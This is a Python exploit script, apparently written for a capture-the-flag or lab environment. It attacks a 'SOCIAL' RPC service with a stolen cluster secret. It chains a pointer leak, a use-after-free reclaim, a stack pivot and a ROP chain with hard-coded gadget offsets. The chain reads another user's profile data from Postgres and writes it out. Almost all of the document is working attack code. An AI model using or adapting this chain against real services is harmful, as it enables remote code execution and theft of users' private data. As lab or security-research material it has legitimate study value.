#!/usr/bin/env python3
"""v4 second stage: RCE inside the SOCIAL service over RPC.

Chain (all framed with the stolen cluster_secret, sid=SOCIAL):

  1. PROFILE_STYLE (op 9, v4) caches a StyleView for the caller and *leaks*
     its dispatch pointer in the reply -> SOCIAL PIE base.
  2. PROFILE_STYLE again frees the old StyleView but leaves the map slot
     dangling (use-after-free).
  3. PROFILE_APPLY (op 10) reads a payload of exactly the same heap chunk
     size as StyleView, so the RpcServer's `std::vector<uint8_t> payload`
     reclaims the freed object with attacker bytes (nulls allowed). The
     cached view's dispatch pointer (offset 8) is thus attacker-controlled
     -> controlled indirect call `view->apply(view, out)`.
     `blob` = social_style_pivot (`lea 0x1000(%rdi),%rsp; ret`), which pivots
     the stack into our payload's `rop` field -> arbitrary ROP.

The ROP reads a victim profile's `about` straight from Postgres via the
service's own `db_read_about(uid, out, cap)` and exfiltrates it.

Offsets are for the current build (see docs). Re-derive after any source
change.
"""
import os, socket, struct, sys, time, json
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

# ---- SOCIAL v4 offsets (NO_STRIP, builder-matched) ------------------------
STYLE_PLAIN = 0xA7C70   # style_plain (the leaked StyleView dispatch)
PIVOT       = 0xA75C0   # lea 0x1000(%rdi), %rsp ; ret
POP_RDI     = 0xA66EF
POP_RSI     = 0xA7447
POP_RDX     = 0x18C553
WRITE_PLT   = 0xA3D60
DB_READ     = 0xA9530   # int db_read_about(uint64_t uid, char* out, size_t cap)
DUMP_BUF    = 0x3F96C0  # char g_dump_buf[1024]

PROFILE_STYLE = 9
PROFILE_APPLY = 10
SID_SOCIAL    = 2


def _recvn(s, n, t=6):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed (%d/%d)" % (len(b), n))
        b += c
    return b


def _rpc(sock, secret, opcode, payload, rid=1):
    sock.sendall(radio.rpc_frame(secret, SID_SOCIAL, opcode, payload, rid=rid))
    hdr = _recvn(sock, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(sock, plen) if plen else b""


def exploit(social_host, social_port, secret, uid, token, target_uid,
            exfil_fd=1, exfil_len=1024, port=None):
    """RCE in SOCIAL and exfiltrate profiles.about for target_uid to exfil_fd."""
    tok = token.encode() if isinstance(token, str) else token
    tokf = tok.ljust(36, b"\x00")[:36]

    sock = socket.create_connection((social_host, social_port), timeout=8)

    # 1. cache a StyleView and leak its dispatch pointer (SOCIAL base)
    b = _rpc(sock, secret, PROFILE_STYLE, struct.pack("<Q36s512s", uid, tokf, b"x"))
    if b[0] != 0:
        raise RuntimeError("PROFILE_STYLE#1 status %d" % b[0])
    leak = struct.unpack("<Q", b[1:9])[0]
    base = leak - STYLE_PLAIN

    # 2. refresh -> frees the view, leaves the map slot dangling
    b = _rpc(sock, secret, PROFILE_STYLE, struct.pack("<Q36s512s", uid, tokf, b"y"))
    if b[0] != 0:
        raise RuntimeError("PROFILE_STYLE#2 status %d" % b[0])

    # 3. reclaim the freed view with a raw payload and hijack the dispatch
    chain = b"".join(struct.pack("<Q", x) for x in [
        base + POP_RDI, target_uid,
        base + POP_RSI, base + DUMP_BUF,
        base + POP_RDX, exfil_len,
        base + DB_READ,
        base + POP_RDI, exfil_fd,
        base + POP_RSI, base + DUMP_BUF,
        base + POP_RDX, exfil_len,
        base + WRITE_PLT,
        base + POP_RDI,
    ])
    fill = b"\x00" * (0x1000 - 56)
    payload = (struct.pack("<Q", uid) + struct.pack("<Q", base + PIVOT) + tokf
               + struct.pack("<I", 0) + fill + chain + b"R" * (0x1000 - len(chain)))
    assert len(payload) == 8192
    try:
        _rpc(sock, secret, PROFILE_APPLY, payload)
    except Exception:
        pass  # the hijacked thread usually crashes after the write
    return base


if __name__ == "__main__":
    import requests, subprocess
    HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
    PORT = int(os.environ.get("RADIO_PORT", "8080"))
    name = [n for n in subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
            if n.endswith("-v4-social-1")][0]
    sip = [x for x in subprocess.check_output(["docker", "inspect", "-f",
        "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}", name]).decode().split()
        if x[:1].isdigit()][0]
    secret = radio.find_secret(4)
    s = requests.Session()
    u = "soc%d" % int(time.time())
    s.post("http://%s:%d/register" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    r = s.post("http://%s:%d/login" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    uid = r.json()["user_id"]; tok = s.cookies.get("session")
    s.post("http://%s:%d/profile/me" % (HOST, PORT), json={"about": "FLAG{local_test}"}, timeout=8)
    base = exploit(sip, 9002, secret, uid, tok, uid)
    print("SOCIAL base =", hex(base), "-> about written to social stdout (docker logs)")
